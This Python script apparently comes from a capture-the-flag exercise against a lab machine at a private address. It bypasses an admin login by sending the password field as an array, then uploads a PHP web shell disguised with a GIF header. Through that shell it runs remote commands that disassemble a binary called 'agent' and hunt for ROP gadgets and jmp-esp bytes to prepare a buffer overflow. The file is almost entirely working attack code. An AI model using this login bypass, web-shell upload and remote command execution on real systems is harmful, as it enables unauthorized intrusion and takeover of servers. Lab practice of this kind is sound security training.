#!/usr/bin/env python3
"""Get full report() disassembly and test eax value"""
import requests, re

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

gif_header = b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('cmd.gif', gif_header + b'<?=`$_GET[1]`?>', 'image/gif')})
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
shell_url = f'http://192.168.1.113/imfadministrator/uploads/{m.group(1)}.gif'

def cmd(command):
    r = s.get(shell_url, params={'1': command})
    content = r.content
    gif_end = content.find(b'\x00;')
    if gif_end != -1:
        return content[gif_end+2:].decode('utf-8', errors='replace').strip()
    return content[len(gif_header):].decode('utf-8', errors='replace').strip()

# Full disassembly of report function
print("=== Full report() disasm ===")
print(cmd("objdump -d /usr/local/bin/agent | sed -n '/<report>:/,/^$/p'"))

# Also check what's at 0x08048563
print("\n=== Context around call *%eax (0x08048563) ===")
print(cmd("objdump -d /usr/local/bin/agent | grep -A2 -B5 '8048563'"))

# Look for ALL gadgets more carefully 
print("\n=== All gadgets in binary ===")
print(cmd("ROPgadget --binary /usr/local/bin/agent 2>/dev/null | head -50"))

# Check if ROPgadget is installed
print("\n=== ROPgadget check ===")
print(cmd("which ROPgadget 2>/dev/null; pip3 list 2>/dev/null | grep -i rop"))

# Alternative: manual search for useful byte sequences
# jmp esp = ff e4, call esp = ff d4, push esp; ret = 54 c3
print("\n=== Manual byte search ===")
print(cmd("python3 -c \"data=open('/usr/local/bin/agent','rb').read(); [print(hex(i+0x8048000)) for i in range(len(data)) if data[i:i+2]==bytes([0xff,0xe4])]\" 2>&1"))

# Also search in .text section specifically
print("\n=== All ff patterns in binary ===")
print(cmd("python3 -c \"data=open('/usr/local/bin/agent','rb').read(); [print(hex(i+0x8048000),hex(data[i]),hex(data[i+1])) for i in range(len(data)-1) if data[i]==0xff and data[i+1] in [0xe4,0xd4,0xd0,0xe0]]\" 2>&1"))
